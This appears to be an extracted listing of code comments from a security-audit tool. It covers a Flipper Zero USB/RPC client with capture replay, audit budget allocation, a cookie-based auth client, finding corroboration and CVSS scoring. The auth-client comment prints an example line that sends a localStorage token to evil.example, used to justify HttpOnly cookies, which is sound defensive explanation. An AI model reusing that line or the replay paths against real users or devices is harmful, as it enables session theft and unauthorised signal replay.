 *    `decode error` burst the V0.5 spike recorded (docs/v05-verdict.md, the
 *    flipper-rpc-drain item this class closes). One transport, one stream, and
 *    the front of it is garbage.
 *
 *  HOW IT SYNCS
 *    Until it has seen one frame that VALIDATES, it does not trust the length
 *    prefix. It hunts: at each offset it reads a candidate length, slices the
 *    candidate frame, and asks `validate` (in the spike, "does this decode as a
 *    PB_Main?"). The first candidate that validates is real; everything before
 *    it was the CLI banner and is discarded. From then on it is SYNCED and
 *    trusts the length prefix like the plain reader - until a trusted frame
 *    fails to validate, which means the stream desynced (a dropped byte, a
 *    device reset) and it drops back to hunting.
 *
 *    validate must be cheap and total: it is called on candidate slices that are
 *    usually garbage, so it must never throw. The spike wraps the protobuf
 *    decode in a try/catch to satisfy that.
 */
```

**Line 195** 

```
/** True once a validating frame has been seen and the length prefix is trusted. */
```

**Line 211** 

```
/** Synced path: trust the prefix, but re-validate so a desync is caught. */
```

**Line 217** 

```
// A trusted length that is not even a valid varint (six-plus continuation
```

**Line 218** 

```
// bytes) means the stream desynced - the framebuffer of a screen frame is
```

**Line 219** 

```
// arbitrary binary and hits this. readVarint throwing must not kill the
```

**Line 220** 

```
// read loop; drop back to hunting and re-lock.
```

**Line 227** 

```
// A trusted length this large means the stream desynced. Hunt instead of
```

**Line 228** 

```
// throwing - a spike over a noisy link should recover, not die.
```

**Line 234** 

```
// body not all here yet
```

**Line 242** 

```
// Length looked right but the body did not decode: we are no longer synced.
```

**Line 247** 

```
/**
   * Unsynced path: scan for the first offset whose framed slice validates. That
   * slice is the first real frame; the bytes before it are discarded as the CLI
   * banner. Returns null (and trims old garbage) when no frame validates yet.
   */
```

**Line 259** 

```
// A too-long varint at this offset is not a frame start - the binary of
```

**Line 260** 

```
// a screen frame is full of high-bit bytes. Skip it and try the next,
```

**Line 261** 

```
// rather than letting the throw escape and end the read loop.
```

**Line 264** 

```
// incomplete varint from here on: wait for more bytes
```

**Line 268** 

```
// this candidate is not fully here yet
```

**Line 272** 

```
// discard the garbage prefix AND the frame
```

**Line 278** 

```
// Nothing validated. Keep only the tail, so unbounded garbage cannot grow
```

**Line 279** 

```
// memory, while never dropping less than a whole real frame's worth.
```

**Line 284** 

```
/** Forget everything buffered and drop back to hunting. */
```

## src/flipper/proto-loader.ts

[Back to top](#table-of-contents)

**Line 1** (kept in code)

```
/**
 * ===========================================================================
 *  FLIPPER F.4  CODEC - a bundled, eval-free protobuf codec
 * ===========================================================================
 *
 *  WHAT THIS IS
 *    Builds the PbCodec the RPC session (F.3) uses, from a PRECOMPILED static
 *    module (flipper-proto.js) generated once from the Flipper schema. It is a
 *    lazy dynamic import, so the schema is its own chunk fetched only when the
 *    Device tab connects.
 *
 *  WHY PRECOMPILED, NOT PARSED AT RUNTIME (this is the CSP story, in full)
 *    First cut loaded protobufjs from a CDN - the CSP blocked the script. Second
 *    cut bundled protobufjs and parsed the operator's .proto at runtime - but
 *    protobufjs builds its encode/decode with new Function(), and a strict CSP
 *    forbids 'unsafe-eval' (rightly, for a security tool), so every encode threw
 *    "Evaluating a string as JavaScript violates ...". protobufjs 8 has no
 *    runtime switch for that.
 *
 *    The fix that actually holds: generate a STATIC module at build time with
 *    `npm run proto:gen`. Its encode/decode are plain functions over
 *    protobufjs/minimal's Reader/Writer - no code generation, no eval - so it
 *    runs under a CSP with neither 'unsafe-eval' nor a CDN allowance. The .proto
 *    sources live in src/flipper/proto/ and the generated module is committed
 *    beside them; nothing is fetched or parsed at runtime.
 *
 *  RESUME(flipper-proto-version) BLOCKED
 *    The vendored schema is the PUBLIC flipperdevices/flipperzero-protobuf set.
 *    The fields this app uses (system.info, storage, gui screen stream, app
 *    start) have been stable for a long time, so it decodes real devices today.
 *    If an operator's Momentum build adds or renumbers a field this app reads,
 *    drop that build's .proto into src/flipper/proto/ and re-run proto:gen.
 *
 *  EDIT THIS FILE WHEN
 *    - the codec's options change (longs, defaults), or the message the app
 *      speaks moves to a different root type than PB.Main.
 */
```

**Line 40** 

```
/**
 * Build the codec from the bundled static schema. Async and dynamic-imported so
 * the schema is a lazy chunk, not weight on first paint; it does no IO and never
 * evaluates a string, so under a strict CSP it simply works.
 */
```

**Line 60** 

```
// Decode WITHOUT defaults, so only fields actually present on the wire
```

**Line 61** 

```
// appear. A real Flipper frame sets at least one (command_id on an ack, a
```

**Line 62** 

```
// response or gui_screen_frame on the rest); a slice of the ASCII CLI
```

**Line 63** 

```
// banner that happens to decode sets none, so an empty object means "not a
```

**Line 64** 

```
// real frame - keep hunting" rather than a false sync.
```

## src/flipper/rpc.ts

[Back to top](#table-of-contents)

**Line 1** (kept in code)

```
/**
 * ===========================================================================
 *  FLIPPER F.3  RPC SESSION - correlate replies, assemble streamed responses
 * ===========================================================================
 *
 *  WHAT THIS IS
 *    The logic that sits between the raw byte transport (F.2) and a caller who
 *    wants system.info as a record. It frames requests, feeds the incoming
 *    stream through the syncing reader (F.1), and turns the reply stream into an
 *    answer. It is the part of the decoded tier that is pure logic, so it lives
 *    here and is unit tested - the same split as framing.ts.
 *
 *  THE TWO BUGS THIS ENCODES THE FIX FOR
 *    The V0.5 spike hit both, and docs/v05-verdict.md records them:
 *
 *    1. COMMAND_ID CORRELATION. Flipper answers start_rpc_session with an empty
 *       ack that carries a DIFFERENT command_id. The first system.info call read
 *       that ack, saw no properties, and returned {}. A reply is only ours if its
 *       command_id equals the request's, so every request uses a fresh id and
 *       skips anything that does not match.
 *
 *    2. HAS_NEXT ASSEMBLY. A system.info answer is not one message - it is a
 *       stream of key/value messages, has_next=true on every one until the last.
 *       Reading a single message returns one property. So a request collects
 *       until it sees has_next falsey on a reply that is ours.
 *
 *  THE PROTOBUF BOUNDARY IS INJECTED, ON PURPOSE
 *    This file never imports protobufjs. The codec (encode a request object,
 *    decode a frame to a PB.Main) is passed in. That keeps protobufjs out of the
 *    bundle here and out of the tests: the panel builds a real codec from the
 *    operator's .proto set (RESUME(flipper-proto-version), F.4), and the test
 *    builds a fake one. The correlation logic is identical either way, which is
 *    the only logic worth testing.
 *
 *  EDIT THIS FILE WHEN
 *    - a new command profile is added (add a request/extract pair, keep it named),
 *    - or the reply-assembly rule changes for a newer firmware.
 */
```

**Line 41** 

```
/**
 * The shape every Flipper RPC message shares: a correlation id and a
 * continuation flag. The content fields (system_device_info_response, ...) are
 * whatever the .proto defines, so they are read through an index signature.
 */
```

**Line 52** 

```
/**
 * The protobuf seam. `encode` turns a plain request object into wire bytes (no
 * length prefix - the session adds that); `decode` turns one frame's bytes into
 * a PB.Main. `decode` MUST throw on bytes that are not a valid PB.Main, because
 * the syncing reader uses that throw to tell a real frame from CLI garbage.
 */
```

**Line 61** 

```
/**
   * Optional STRICT check for the frame reader's sync (F.1). decode() is lenient
   * - protobuf is not self-delimiting, so a slice of the CLI banner can decode
   * without throwing and falsely lock the framing. A codec supplies validate to
   * reject a frame that decoded to nothing real (no field actually on the wire),
   * which keeps the reader from syncing on ASCII garbage. When absent, the
   * reader falls back to "decode did not throw".
   */
```

**Line 72** 

```
/** How long to wait for a reply before giving up on a request. */
```

**Line 79** 

```
/** Handlers for UNSOLICITED streamed messages, keyed by content field. */
```

**Line 83** 

```
/**
   * @param codec  the protobuf encode/decode pair (injected, see the header).
   * @param write  sends one already-length-prefixed frame to the device.
   */
```

**Line 91** 

```
// A candidate frame is real iff it validates; the reader discards the CLI
```

**Line 92** 

```
// banner before the first one. Prefer the codec's STRICT validate (rejects a
```

**Line 93** 

```
// frame that decoded to nothing real), which stops the reader locking onto
```

**Line 94** 

```
// ASCII garbage; fall back to "decode did not throw". validate must not throw.
```

**Line 106** 

```
/** True once the CLI banner is past and the stream is framed. */
```

**Line 111** 

```
/**
   * Hand the session whatever the transport read. A message that carries a
   * subscribed field (a screen frame, say) goes to that handler; everything else
   * is queued for the request/response path.
   */
```

**Line 118** 

```
// The reader already proved this decodes; decoding again here is the one
```

**Line 119** 

```
// extra parse, and it keeps the reader's validator side-effect free.
```

**Line 125** 

```
/**
   * Route a message to a streamed-field handler if one is registered. Returns
   * true when it was consumed, so it is not also queued as a reply. Screen
   * frames arrive unsolicited (command_id 0), so the correlation path never
   * wants them.
   */
```

**Line 141** 

```
/** Subscribe to an unsolicited streamed field. Returns an unsubscribe fn. */
```

**Line 153** 

```
/** Resolve with the next message, or reject after `timeoutMs`. */
```

**Line 160** 

```
// Drop the waiter so a late message does not resolve a dead request.
```

**Line 175** 

```
/**
   * Send a request and gather every reply that carries its command_id, running
   * `collect` on each, until a reply of ours has has_next falsey. Replies for a
   * different id (the handshake ack, a slow previous request) are skipped.
   */
```

**Line 189** 

```
// not ours - skip the ack
```

**Line 195** 

```
// -- Named command profiles. Never a raw CLI string; always a typed object. --
```

**Line 197** 

```
/**
   * Read system.info: the transport proof and the first useful command. Returns
   * the device's key/value properties assembled from the reply stream.
   */
```

**Line 216** 

```
/**
   * List a storage path. Returns each entry with enough to browse: whether it is
   * a directory (so the UI can descend) and its size. Flipper's File.type is an
   * enum where 1 is a directory; size arrives as a string under longs:String.
   */
```

**Line 247** 

```
/**
   * Read a file off the device. The response streams the bytes in chunks
   * (has_next until the last), so this concatenates every chunk of ours into one
   * buffer. A Flipper's .nfc/.sub/.ir/BadUSB files are plain text, which is why
   * the panel can hand what this returns straight to the audit pipeline.
   */
```

**Line 279** 

```
/**
   * Start mirroring the device screen. The Flipper answers with an Empty ack and
   * then streams gui_screen_frame messages (command_id 0) until stopped; each
   * carries the 1024-byte page-packed framebuffer. Fire-and-forget on the write:
   * the ack lands in the inbox with our id and a later request skips it by id.
   */
```

**Line 293** 

```
/** Stop the screen mirror and drop the frame handler. */
```

**Line 299** 

```
/**
   * Launch an app on the device, opening `path` in it - the emulate/replay path.
   * `name` is the firmware's app id (e.g. "NFC", "Sub-GHz"); `path` is the saved
   * capture. The device answers with a status; a non-zero one (app already open,
   * unknown app) is surfaced rather than swallowed. The actual RF/NFC emission
   * is then the operator's to trigger on the device, as it must be.
   */
```

**Line 320** 

```
/** Send one command with a fresh id and await its correlated reply. */
```

**Line 333** 

```
/** Frame and write one command with a fresh id, without awaiting a reply. */
```

**Line 339** 

```
/** One entry from a storage listing: a file or a directory, with its size. */
```

## src/flipper/screen.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  FLIPPER F.5  SCREEN - decode the mirrored framebuffer
 * ===========================================================================
 *
 *  WHAT THIS IS
 *    The Flipper streams its display as a 1024-byte framebuffer (gui_screen_frame,
 *    F.3). This turns that into pixels a canvas can paint. It is pure logic with
 *    no DOM, so the packing - the one part that is easy to get subtly wrong - is
 *    unit tested; the panel does the drawing.
 *
 *  THE PACKING (same as the SSD1306-style display it drives)
 *    128 columns x 64 rows, one bit per pixel. Bytes are column-major in 8-row
 *    PAGES: byte index (page * 128 + x) holds the eight vertical pixels of
 *    column x in that page, LSB at the top of the page. So the pixel at (x, y)
 *    is bit (y & 7) of byte ((y >> 3) * 128 + x).
 *
 *  EDIT THIS FILE WHEN
 *    - a firmware changes the framebuffer size or orientation (the RPC carries an
 *      orientation field; wire it here if a rotated device shows up).
 */
```

**Line 24** 

```
// 1024
```

**Line 26** 

```
/** True when pixel (x, y) is lit in this framebuffer. Out-of-range is off. */
```

**Line 34** 

```
/**
 * Expand a framebuffer into RGBA pixels for a 128x64 ImageData, lit pixels in
 * `on` and the rest in `off`. Colours are [r,g,b]; alpha is always opaque.
 */
```

## src/flipper/webserial.ts

[Back to top](#table-of-contents)

**Line 1** (kept in code)

```
/**
 * ===========================================================================
 *  FLIPPER F.2  WEB SERIAL TRANSPORT - the browser talks to the device
 * ===========================================================================
 *
 *  WHAT THIS IS
 *    The production port of the V0.5 spike's USB path (scripts/flipper-spike.html,
 *    verdict KEEP in docs/v05-verdict.md). It opens a Flipper over Web Serial,
 *    hands the CLI to the protobuf RPC, and streams raw bytes back to a consumer.
 *    It knows about the WIRE, not the CONTENT: framing is delegated to the tested
 *    module (F.1), and decoding a PB.Main is the caller's job, because the .proto
 *    set is the operator's firmware version, not ours (RESUME(flipper-proto-version)).
 *
 *  WHY BROWSER ONLY
 *    navigator.serial exists only in a Chromium page in a SECURE CONTEXT after a
 *    user gesture opens the chooser. So this file is imported by the client
 *    (C8.12 DevicePanel) and never by the server. Importing it in Node would
 *    reference a global that is not there - hence the availability guard.
 *
 *  THE GUARD RAILS FROM THE SPIKE, KEPT
 *    - refuses when Web Serial is missing or the context is insecure;
 *    - fails CLOSED when the chooser is denied - no silent reconnect;
 *    - never types a raw CLI string on the operator's behalf beyond the one
 *      documented handshake step (start_rpc_session); real commands are framed
 *      protobuf, assembled by the caller.
 *
 *  THE SCHEMA IS BUNDLED, NOT FETCHED
 *    Decoding these frames into system.info uses a precompiled static codec
 *    (F.4), bundled and eval-free so it runs under the CSP. The marker for
 *    reconciling that schema against an exact firmware build lives there, not
 *    here; this file only moves bytes.
 *
 *  EDIT THIS FILE WHEN
 *    - the BLE path lands (a sibling transport with the same onChunk contract),
 *    - or the handshake string changes for a newer firmware.
 */
```

**Line 38** (kept in code)

```
/**
 * Minimal Web Serial typings. The DOM lib does not ship these yet, and pulling
 * @types/w3c-web-serial for three methods is more dependency than it earns. Only
 * what this file touches is declared; widen it if the transport grows.
 */
```

**Line 57** 

```
/** The one handshake the spike proved: CLI hands the line to the RPC session. */
```

**Line 62** 

```
/** Every raw chunk the device sends, before any framing. */
```

**Line 64** 

```
/** A human-readable transport event, for the panel's log. */
```

**Line 66** 

```
/** The read loop ended (device unplugged, port closed). */
```

**Line 70** 

```
/** True when this browser can even attempt a USB connection. */
```

**Line 80** 

```
/** True when this browser exposes Web Bluetooth (the BLE path, not yet built). */
```

**Line 100** 

```
/**
   * Open the chooser, connect, and start the RPC session. Throws with a plain
   * message the panel can show; on any failure it leaves NO half-open port
   * behind, so the next attempt does not hit "port already open" instead of the
   * real cause. A denied chooser is a normal outcome, not an error to retry.
   */
```

**Line 115** 

```
// Denied or dismissed: fail closed, say why, do not reconnect silently.
```

**Line 137** 

```
/**
   * Write raw bytes to the device, exactly as given.
   *
   *  THIS DOES NOT FRAME, ON PURPOSE. The RPC session (F.3) already length-
   *  prefixes every command with F.1 framing before handing the bytes here.
   *  When this method also framed, each command went out double-prefixed and the
   *  Flipper answered ERROR_DECODE (command_status 2) with command_id 0, so every
   *  request timed out. One framing layer, and it is the caller's.
   */
```

**Line 159** 

```
// A consumer that throws on one chunk (a decode hiccup) must not tear
```

**Line 160** 

```
// down the transport - log it and keep reading. Only a real transport
```

**Line 161** 

```
// error (the outer catch) ends the loop.
```

**Line 181** 

```
/** Release every lock and close the port, swallowing the errors teardown races. */
```

**Line 186** 

```
/* reader may already be released */
```

**Line 191** 

```
/* already released */
```

**Line 196** 

```
/* already released */
```

**Line 201** 

```
/* already closed */
```

## src/lib/allocate.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  L.6  ALLOCATION - which files to audit when the budget cannot cover them
 * ===========================================================================
 *
 *  THE SITUATION
 *    A pull request changes fifteen files. The remaining monthly budget pays
 *    for nine of them. Which nine?
 *
 *    What the code does today is take them in the order they arrive and stop
 *    when the budget refuses. That is arbitrary: the order is whatever the
 *    diff happened to list, so the deciding factor is alphabetical.
 *
 *    A 40-line configuration file with a committed credential and a
 *    2,000-line vendored library cost very different amounts and are worth
 *    very different amounts, and arrival order knows about neither.
 *
 *  ===========================================================================
 *  THIS IS THE 0/1 KNAPSACK PROBLEM
 *  ===========================================================================
 *    Items with a weight and a value, a sack with a capacity, maximise value
 *    without exceeding capacity, and each item is taken whole or not at all.
 *
 *        maximise    sum over i of  v_i * x_i
 *        subject to  sum over i of  w_i * x_i  <=  C
 *        where       x_i in {0, 1}
 *
 *    Here: w_i is the estimated cost in tokens, v_i is the expected value of
 *    auditing that file, C is what the budget will still allow.
 *
 *    "0/1" is not a detail. A file cannot be half audited - a model given
 *    the first 60% of a file will confidently report on code it cannot see
 *    the rest of - so the fractional relaxation, where the greedy
 *    value-per-weight rule is provably optimal, does not apply.
 *
 *  ---------------------------------------------------------------------------
 *  WHY NOT GREEDY, WHICH IS WHAT MOST PEOPLE WOULD WRITE
 *  ---------------------------------------------------------------------------
 *    Sort by value per token, take from the top while it fits. It is one line
 *    and it is usually fine, which is what makes it dangerous.
 *
 *    It has no bound on how bad it can be. Capacity 100, and two items:
 *
 *        A   weight   1   value   2      ratio 2.0
 *        B   weight 100   value 100      ratio 1.0
 *
 *    Greedy takes A for its better ratio, then B no longer fits, and stops
 *    with a value of 2 out of an available 100. It captured 2% of what was
 *    there, and nothing about the result announces that it went wrong.
 *
 *    Scaled up, that is a budget spent on a dozen tiny files while the one
 *    that mattered was skipped. The dynamic program below is exact, and on
 *    the sizes involved here - tens of files - it costs microseconds.
 *
 *  ---------------------------------------------------------------------------
 *  THE ALGORITHM
 *  ---------------------------------------------------------------------------
 *    Standard dynamic program. best[c] is the greatest value achievable with
 *    capacity exactly c or less.
 *
 *        for each item i:
 *          for c from C down to w_i:
 *            best[c] = max( best[c], best[c - w_i] + v_i )
 *
 *    THE DESCENDING INNER LOOP IS THE WHOLE CORRECTNESS ARGUMENT. Iterating
 *    upward would let best[c - w_i] already include item i, so the same item
 *    could be taken twice - which silently solves the UNBOUNDED knapsack
 *    instead, a different problem with a different and wrong answer. It is
 *    a one-character difference and it does not throw.
 *
 *    Complexity is O(n * C) time and O(C) space for the values, plus O(n * C)
 *    bits for the reconstruction table. With costs quantised to a coarse unit
 *    (see below) C stays small.
 *
 *  ---------------------------------------------------------------------------
 *  QUANTISATION, AND WHY IT IS SAFE HERE
 *  ---------------------------------------------------------------------------
 *    The dynamic program needs integer weights. Token counts are already
 *    integers but can run to tens of thousands, which would make C large for
 *    no benefit, since the cost estimate is itself approximate.
 *
 *    So costs are divided into units and ROUNDED UP. Rounding up means the
 *    plan never claims to fit something that does not, which is the only
 *    direction that matters: the alternative is a plan that overruns the
 *    budget it was built to respect.
 *
 *  ===========================================================================
 *  WHERE THE VALUE ESTIMATE COMES FROM, STATED HONESTLY
 *  ===========================================================================
 *    The algorithm is exact given its inputs. The value input is a heuristic,
 *    and it is the weak part of this file.
 *
 *    Knowing the true value of auditing a file requires auditing it, which is
 *    the thing being rationed. So value is estimated from what is knowable
 *    beforehand: what the free deterministic detectors already found in it,
 *    and what kind of file it is.
 *
 *    That estimate is defensible but it is an estimate, and no amount of
 *    exactness in the optimiser improves it. Saying so is better than
 *    presenting a knapsack solution as though the whole answer were rigorous.
 */
```

**Line 105** 

```
/** Estimated cost, in tokens. */
```

**Line 107** 

```
/** Estimated value of auditing it. Any positive scale; only ratios matter. */
```

**Line 118** 

```
/**
 * Choose the highest-value subset that fits.
 *
 * @param unit tokens per unit of capacity. Larger is faster and coarser.
 */
```

**Line 137** 

```
// ROUNDED UP, so a plan never claims something fits when it does not.
```

**Line 145** 

```
// best[c] = greatest value achievable within capacity c.
```

**Line 148** 

```
// take[i][c] = was item i taken in the best solution for capacity c.
```

**Line 149** 

```
// A bit per cell rather than storing subsets, so reconstruction is exact
```

**Line 150** 

```
// without the memory a naive table would need.
```

**Line 156** 

```
// cannot fit at any capacity
```

**Line 158** 

```
// DESCENDING. See the note above: ascending solves a different problem.
```

**Line 168** 

```
// Walk the decisions back to recover which items were chosen.
```

**Line 181** 

```
// Restored to input order: the caller asked about files, and a plan that
```

**Line 182** 

```
// reorders them for no reason is harder to read against the diff.
```

**Line 194** 

```
/**
 * The greedy alternative, kept for comparison rather than for use.
 *
 * Exported so a test can demonstrate the gap on the adversarial case in the
 * notes above. A claim that one algorithm beats another is worth more when
 * the loser is present and losing.
 */
```

**Line 230** 

```
/** Characters, from which the token cost is estimated. */
```

**Line 232** 

```
/** Findings the free deterministic detectors already produced. */
```

**Line 234** 

```
/** Whether this pull request touched it. */
```

**Line 238** 

```
/**
 * Estimate the value of auditing one file.
 *
 * A HEURISTIC. Knowing the real answer means auditing the file, which is the
 * resource being rationed, so this uses only what is free to know first.
 *
 *   A deterministic hit is the strongest signal available. A file already
 *   known to contain a committed credential is a file where somebody was
 *   careless, and carelessness clusters.
 *
 *   Size contributes sub-linearly. A file twice as long does not hold twice
 *   the vulnerabilities - it usually holds more boilerplate - and a linear
 *   term would let one vendored bundle dominate the plan.
 *
 *   Vendored, generated and lockfile paths are heavily discounted. Nobody
 *   wrote them, so nobody will fix a finding in them, and the dependency
 *   scanner already covers lockfiles for free.
 */
```

**Line 263** 

```
// Square root, so size matters but cannot dominate.
```

**Line 266** 

```
// The one signal that is evidence rather than guesswork.
```

**Line 271** 

```
// Files that tend to concentrate security decisions.
```

**Line 278** 

```
/** Tokens, roughly, for a payload of this many characters. */
```

**Line 283** 

```
/** Plan a set of files against a token budget. */
```

## src/lib/auth-client.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  AUTH CLIENT - the browser half of sessions
 * ===========================================================================
 *
 *  WHAT REPLACED WHAT
 *    This file replaces src/lib/supabase.ts. Authentication is now argon2id
 *    and a sessions table this project owns (server sections 5.5 and 5.6),
 *    reached over three endpoints.
 *
 *  THE INTERESTING PART: THERE IS NO TOKEN IN THIS FILE
 *    Nothing here reads, stores, or sends a session token, because it CANNOT.
 *    The token lives in an HttpOnly cookie, which JavaScript is forbidden to
 *    see. The browser attaches it automatically; this code never touches it.
 *
 *    That is the entire security argument for moving off a localStorage
 *    token. With one, an attacker who gets any script onto the page steals
 *    the session in a line:
 *
 *        fetch("https://evil.example/?t=" + localStorage.getItem("token"))
 *
 *    With an HttpOnly cookie there is nothing for that line to read. The
 *    attacker can still make requests AS the user while their script runs -
 *    which is why SameSite=Strict and a Content Security Policy also matter -
 *    but they cannot take the session away with them.
 *
 *  WHY credentials: "same-origin"
 *    Cookies are not sent by fetch() unless asked for. Same-origin rather
 *    than "include" because the API is served from the same origin as the
 *    app, and "include" would send credentials cross-origin too - a wider
 *    grant than anything here needs.
 *
 *  WHAT IS DELIBERATELY MISSING
 *    Sign-up. The old client offered supabase.auth.signUp, which combined
 *    with "any valid session is an operator" meant anyone on the internet
 *    could register and reach command execution. Accounts are now created by
 *    an operator with shell access: npm run analyst -- --create.
 */
```

**Line 54** 

```
/**
 * Who is signed in, or null.
 *
 * Null for 401 rather than an error: "nobody is signed in" is a normal state
 * on first load, not a failure worth showing anyone.
 */
```

**Line 66** 

```
// Offline, or the server is down. Treated as signed out, because from the
```

**Line 67** 

```
// interface's point of view that is what it means.
```

**Line 72** 

```
/**
 * Sign in. Throws with a message worth showing on failure.
 *
 * The challenge token travels as a header rather than in the body (3.16), so
 * the credentials this posts are exactly the credentials and nothing else.
 * Absent when the server has no CAPTCHA configured, which is the default.
 */
```

**Line 98** 

```
// The token is NOT in this response. It arrived as a Set-Cookie the browser
```

**Line 99** 

```
// has already stored and this code cannot read.
```

**Line 103** 

```
/**
 * Sign out.
 *
 * `everywhere` revokes every session for the account, not just this browser -
 * the thing to do when a laptop goes missing.
 */
```

**Line 116** 

```
// The cookie is cleared by the server's response; if the request never
```

**Line 117** 

```
// arrived there is nothing useful to tell the user, and the interface
```

**Line 118** 

```
// should still return to a signed-out state.
```

## src/lib/corroborate.ts

[Back to top](#table-of-contents)

**Line 1** (kept in code)

```
/**
 * ===========================================================================
 *  L.6  CORROBORATION - a finding two detectors agree on is worth more
 * ===========================================================================
 *
 *  THE IDEA, IN ONE LINE
 *    A finding that survived an independent check is worth more than one that
 *    did not. Exploitation (Shannon's approach) is the strongest form of that
 *    check and is out of scope here for the reasons in docs/CORROBORATION.md;
 *    agreement between two of Sentinel's own detectors is a much weaker form,
 *    and it is free. This module finds those agreements. risk.ts turns them
 *    into a small, bounded nudge on the ranking.
 *
 *  MATCHING IS THE HARD PART, AND IT IS DELIBERATELY CONSERVATIVE
 *    Two findings corroborate only when they are claims about the SAME
 *    underlying fact. Joining two findings that are not about the same fact is
 *    worse than doing nothing: it amplifies noise while looking rigorous. So a
 *    pair is matched only on a strong, shared coordinate:
 *
 *      port     both name the same TCP/UDP port (host config vs a scan)
 *      package  both name the same name@version (a lockfile vs installed)
 *      location both sit on overlapping, SPECIFIC source lines (model vs
 *               secret on the same line)
 *
 *    and never two findings from the SAME detector - a detector agreeing with
 *    itself is not corroboration.
 *
 *  THE TIER IS THE ACTUAL INTELLECTUAL CONTENT
 *    Not all agreement is equal. Two detectors reading the same file share an
 *    input, so they can be wrong together - a misleading fixture fools both.
 *    A config file read on the machine and a TCP handshake completed from OFF
 *    it are separate observations that can only agree by accident if the fact
 *    is true. So:
 *
 *      same-input       both observed the same artifact       weaker
 *      different-input  one on the machine, one over the network   stronger
 *
 *    The only genuinely independent pair Sentinel has today is host + scanner,
 *    which is why "spans the network boundary" is exactly the tier rule below.
 *
 *  THIS DOES NOT SHIP INTO THE RANKING YET, ON PURPOSE
 *    docs/CORROBORATION.md is explicit: build the mechanism, then MEASURE on
 *    the corpus whether corroborated findings are actually more often real,
 *    and only wire it into the default ranking if they are. Until then the
 *    multiplier lives in exposureOf but the pipeline keeps calling plain
 *    byRisk. See RESUME(corroboration-measured).
 *
 *  EDIT THIS FILE WHEN
 *    - a new shared-fact coordinate is worth matching on (add a key extractor,
 *      keep it conservative), or the tier rule changes.
 */
```

**Line 58** 

```
/** The other detectors whose findings agree on the same fact. */
```

**Line 60** 

```
/** The shared fact, in words, so the nudge is interrogable. */
```

**Line 64** 

```
/**
 * Detectors that observe from OFF the machine. Agreement across this boundary
 * is the only genuinely independent evidence Sentinel has - see the header and
 * docs/CORROBORATION.md sec 5. It is a set so a second network detector (a
 * future one) joins the rule without touching tierFor.
 */
```

**Line 73** 

```
// Spans the on-machine/off-machine boundary exactly when one side is a
```

**Line 74** 

```
// network detector and the other is not.
```

**Line 79** 

```
/** different-input is the stronger tier; keep it when a finding matches both. */
```

**Line 86** 

```
/**
 * A source line range is only usable as a match coordinate when it is
 * SPECIFIC. A finding that spans half a file would otherwise "agree" with
 * everything in it, which is the false-pair failure the header warns about.
 */
```

**Line 99** 

```
/**
 * The shared-fact tokens a finding exposes. Empty when it names no coordinate
 * strong enough to match on - which is the common case and the safe default.
 */
```

**Line 107** 

```
// name@version, e.g. "lodash@4.17.15" or "requests@2.19.0 (pip)". The same
```

**Line 108** 

```
// package flagged from a lockfile and from the installed set is one fact.
```

**Line 112** 

```
// A TCP/UDP port. Three forms are seen across detectors: "host:22" (the
```

**Line 113** 

```
// scanner and host both write this), "22/tcp" (nmap/nikto raw text), and
```

**Line 114** 

```
// "port 22" (prose). The host config naming a port and a scan finding the
```

**Line 115** 

```
// same port open is the strong, network-spanning pair.
```

**Line 133** 

```
/** Two ranges overlap, and both are specific enough to trust as a coordinate. */
```

**Line 143** 

```
/**
 * Find which findings corroborate which. Returns an array aligned to the
 * input: entry i is the corroboration for findings[i], or null if nothing
 * independent agreed with it.
 *
 * O(n^2) on purpose - a single report's finding count is small (tens), and the
 * pairwise check is the honest one. If a report ever carried thousands of
 * findings this would be indexed by token, but that is not today's problem and
 * pretending it is would be the wrong complexity to add now.
 */
```

**Line 174** 

```
// A detector agreeing with itself is not corroboration.
```

**Line 179** 

```
// Shared fact token (port or package).
```

**Line 183** 

```
// Otherwise, overlapping specific source lines.
```

## src/lib/cvss.ts

[Back to top](#table-of-contents)

**Line 1** 

```
/**
 * ===========================================================================
 *  L.9  CVSS - the published formula, instead of a regex that guessed at it
 * ===========================================================================
 *
 *  WHAT THIS REPLACES, IN ITS OWN WORDS
 *    dependency.ts carried this admission:
 *
 *      "A CVSS v3 vector string, not a number. The score is not in it - it
 *       is computed from it - so rather than reimplementing the CVSS formula
 *       and getting it subtly wrong, the attack-vector and impact metrics
 *       stand in for a rough band."
 *
 *    That was the right call at the time and it was costing accuracy. The
 *    stand-in read `C:H|I:H|A:H` as High, so a local privilege escalation
 *    needing an existing account scored the same as an unauthenticated
 *    remote takeover. In the published formula those are 7.8 and 9.8, and
 *    the severity scale puts them in different bands.
 *
 *    It matters beyond the label. L.5 ranks by expected loss, and impact
 *    QUADRUPLES per severity step, so a band chosen by regex moved a
 *    finding's position by a factor of four.
 *
 *  WHY IMPLEMENTING IT IS SAFE NOW WHEN IT WAS NOT THEN
 *    The formula is published, fixed, and arithmetic - CVSS v3.1
 *    specification, section 7.1 - and it is checkable against scores NIST
 *    publishes for real CVEs. The test beside this file scores vectors whose
 *    NVD values are known, so "getting it subtly wrong" is a thing that
 *    fails a test rather than a thing nobody notices.
 *
 *    That is the whole difference. Reimplementing a formula with no oracle
 *    is a gamble; reimplementing one with published answers to check against
 *    is just work.
 *
 *  SCOPE, DELIBERATELY
 *    Base score only. Temporal and environmental metrics describe a
 *    particular deployment - is there a patch, how exposed is this host -
 *    and this tool is reading a lockfile. It does not know those, and
 *    inventing them would be worse than omitting them.
 *
 *  EDIT THIS FILE WHEN
 *    - CVSS v4 vectors start appearing in OSV and NVD data
 */
```

**Line 45** 

```
/** The five bands, from the specification's qualitative severity scale. */
```

**Line 49** 

```
/** 0.0 to 10.0, rounded the way the specification rounds. */
```

**Line 52** 

```
/** The version the vector declared, when it declared one. */
```

**Line 57** 

```
/**
 * Metric weights, verbatim from the specification's tables.
 *
 * PR IS TWO TABLES, NOT ONE, and that is the subtlety most reimplementations
 * miss: privileges are worth more to an attacker when the scope changes,
 * because they reach beyond the vulnerable component.
 */
```

**Line 71** 

```
/**
 * The specification's Roundup, which is NOT Math.ceil to one decimal.
 *
 *   Roundup(4.02) is 4.1, and so is Roundup(4.002). Floating point is the
 *   reason the spec defines it in integer arithmetic at all: computing
 *   ceil(x * 10) / 10 on a value that is 4.000000000000001 in binary gives
 *   4.1 where the answer is 4.0, and that single tenth can cross a band
 *   boundary at 4.0, 7.0 or 9.0.
 */
```

**Line 86** 

```
